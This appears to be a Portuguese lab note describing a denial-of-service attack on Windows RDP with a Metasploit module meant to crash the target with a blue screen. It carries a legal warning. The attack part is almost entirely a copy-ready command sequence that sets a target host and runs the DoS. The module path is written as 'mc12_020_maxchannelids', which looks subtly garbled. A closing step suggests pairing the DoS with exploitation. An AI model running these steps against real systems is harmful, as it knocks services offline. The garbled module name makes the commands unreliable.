# 💥 Ataque DoS por RDP (auxiliary/dos/windows/rdp/mc12_020_maxchannelids)

Documentação da sequência de comandos para um **Ataque de Negação de Serviço (DoS)** via **RDP**, utilizando módulo do Metasploit.

> ⚠️ **Aviso legal:** usar técnicas de exploração em sistemas sem autorização é crime. Use apenas em máquinas suas ou em laboratórios isolados.

---

## Visão Geral

Orientado pela nota `ataque_tela_azul`, trata-se de um **Ataque DoS (Denial of Service) no protocolo RDP**, que visa sobrecarregar/explorar o alvo até derrubar a conexão (no caso, causando efeito de tela azul / BSOD).

---

## Pré-requisitos

| Item | Descrição |
|---|---|
| Metasploit Framework | `msfconsole` instalado |
| IP alvo | Endereço da máquina que será alvo do DoS |
| Ambiente | Laboratório com máquina alvo exposta via RDP |

---

## Passo a passo

```bash
kali:
  msfconsole
  search rdp
  use auxiliary/dos/windows/rdp/mc12_020_maxchannelids
  set rhosts (ip alvo)
  run
```

### Explicação dos comandos

| Comando | Função |
|---|---|
| `msfconsole` | Abre o console do Metasploit |
| `search rdp` | Busca no repositório de módulos módulos relacionados a RDP |
| `use auxiliary/dos/windows/rdp/mc12_020_maxchannelids` | Carrega o módulo de DoS para RDP |
| `set rhosts <ip_alvo>` | Define o host-alvo do ataque |
| `run` | Executa o módulo |

> 💡 O identificador `mc12_020` remete a uma CVE relacionada ao RDP (Microsoft), usada como base do módulo de DoS.

---

## Fluxo completo resumido

```bash
msfconsole
search rdp
use auxiliary/dos/windows/rdp/mc12_020_maxchannelids
set rhosts <IP_ALVO>
run
```

---

## Observações

- Este é um **Ataque de negação de serviço**, não de obtenção de acesso.
- O objetivo é sobrecarregar recursos do RDP até interromper a sessão do usuário.
- Em laboratório, meça o impacto e sempre tenha backup/rollback planejado.

---

## Próximos passos

- Após o DoS, verificar logs/alertas no alvo.
- Para acesso legítimo, combinar com técnicas de exploração (ver outros documentos desta série).

---

## Referência

- Metasploit Framework: https://www.offensive-security.com/metasploit-framework-msfvenom/
